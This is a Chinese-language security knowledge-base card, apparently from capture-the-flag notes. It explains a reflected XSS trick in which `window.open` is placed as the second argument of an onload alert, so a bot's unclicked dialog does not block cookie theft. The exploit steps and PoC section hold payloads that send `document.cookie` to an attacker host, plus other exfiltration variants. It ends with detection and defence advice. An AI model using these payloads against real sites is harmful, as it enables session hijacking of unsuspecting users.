---
id: web-generic-xss-alert-argument-comma-window-open-exfil
title: 反射点在 alert 参数内且 bot 不点弹窗：闭合字符串后用逗号把外带塞进 alert 第二参数（window.open 先求值先执行），弹窗阻塞不影响 cookie 带出
type: scenario
domain: web
path: web/generic/xss
technique: alert-argument-comma-window-open-exfil
tags:
- xss
- alert
- comma-operator
- onload
- bot
- exfiltration
- javascript
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1361
  verified_at: '2026-12-18T14:08:06+08:00'
  notes: 已对照原文与图 40-43 核对：view-source 为 <body onload="alert('Hello, XSS')">；常规 XSS');window.open(...) 被 alert 阻塞、bot 不点弹窗导致收不到 cookie；改成 XSS',window.open(...));// 以逗号把外带作为 alert 第二实参先求值后弹窗，Referer 与收到 flag 的截图证实；卡片与原文一致。未验证点：未实测 bot 行为。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。
url: /docs/web/generic/xss/web-generic-xss-alert-argument-comma-window-open-exfil/
draft: false
kb_aliases:
- alert 参数 逗号 表达式 XSS
- 弹窗阻塞 XSS
- bot 不点 alert
- alert 第二个参数 window.open
- onload alert 注入
- alert 参数 求值 外带
---

## 一句话结论

注入点落在 `<body onload="alert('Hello, <q>')">` 的 alert 参数里时，用常规写法 `XSS');window.open(url);//` 在 `alert(...)` 之后执行，会被 alert 的同步阻塞对话框挡住——bot 不点“确定”，后面的代码永远不跑；把外带塞进 alert 的第二个参数：`XSS',window.open('http://attacker/?${document.cookie}'));//` → `alert('Hello, XSS',window.open(...));//')`——JS 先从左到右求值实参再进入 alert，`window.open` 在阻塞前执行，cookie 先被带出。

## 原理

- **alert 阻塞**：脚本执行到 `alert()` 会停下等待用户关闭对话框；自动化 bot 只加载页面/跑 JS、不点对话框，所以 `alert(...);` 之后的语句不会执行。原文实测：把 `window.open` 放在 alert 后面收不到 cookie。
- **实参在调用前求值**：`alert(a, b)` 先求值 `a` 再求值 `b`，最后才进入 `alert` 函数阻塞。因此把 `window.open(...)` 作为 alert 的第二个实参（逗号分隔）就会在阻塞前运行。
- **payload 结构**：原上下文是 `<body onload="alert('Hello, XSS')">`。在 `XSS` 处注入 `XSS',window.open(\`http://attacker/?${document.cookie}\`));//`：闭合单引号后用逗号 `,` 延续参数列表，`window.open(...)` 成为第二实参，`)` 关闭 alert，`;` 后 `//` 注释掉残余。
- **同类**：阻塞式 `confirm`/`prompt` 同理；第二参数也可以是任意有副作用的表达式（`location=...`、`new Image().src=...`、`fetch(...)`）。

## 触发条件

- 反射内容位于 `alert('...')`（或 `confirm/prompt`）的参数字符串内，单/双引号未被转义（或可闭合）。
- 注入后由 `onload` 等事件自动触发（如 `<body onload=...>`）。
- bot 执行 JS 但不点击弹窗；页面能发出站外带请求（`window.open`/`new Image` 等）。
- 页面允许内联事件（原文 `onload` 内本身就有 alert）。

## 利用步骤

1. view-source 确认上下文：`<body onload="alert('Hello, XSS')">`。
2. 试 `?q=XSS');window.open('http://attacker/?${document.cookie}');//` → 弹窗出现但收不到请求（bot 不点，后面的语句没执行）。
3. 改在参数列表内：`?q=XSS',window.open('http://attacker/?${document.cookie}'));//`。
4. `onload` 时实际执行 `alert('Hello, XSS',window.open(...));//')`：先求值 window.open → 请求发出（弹窗同时出现）→ 攻击者收到 cookie。

## PoC

```text
# 页面源码（示意）
<body onload="alert('Hello, XSS')">

# 失败：alert(...) 阻塞，后面的语句不执行
XSS');window.open(`http://attacker.example/?${document.cookie}`);//

# 成功：把 window.open 放进 alert 第二参数，先求值后弹窗
XSS',window.open(`http://attacker.example/?${document.cookie}`));//
```

## 变体与关联

- **逗号表达式 / 混淆隐藏**：[[web-generic-xss-waf-cold-event-comma-operator-truncation]]、[[web-generic-xss-runtime-function-name-construction-vectors]]。
- **外带方式**：`window.open` 可换 `location='http://attacker/?'+document.cookie`、`new Image().src=...`、`fetch(...)`（CSP 允许时）。
- **变体**：若单引号被转义，可在引号前多加 `\` 吃掉转义（双反斜杠闭合字符串），或 `</script>` 跳出；双引号上下文同理。
- **边界**：若 bot 会点掉 alert 或页面把 alert 重写成异步，则普通 `;` 写法也能成功；CSP 禁 inline 时该上下文本身不可注入。

## 检测与防御

- 检测：WAF 关注 `,window.open`、`',window.` 类参数闭合模式；日志中 alert 上下文反射的请求。
- 防御：上下文输出编码（JS 字符串内用 JSON 编码并转义引号/尖括号）；CSP 禁止内联事件；bot 环境对 dialog 的处理不要误当作“已执行后续脚本”。
- 审计：排查 `onload="alert('...用户输入...')"` 这类把输入拼进事件处理器字符串的模板。
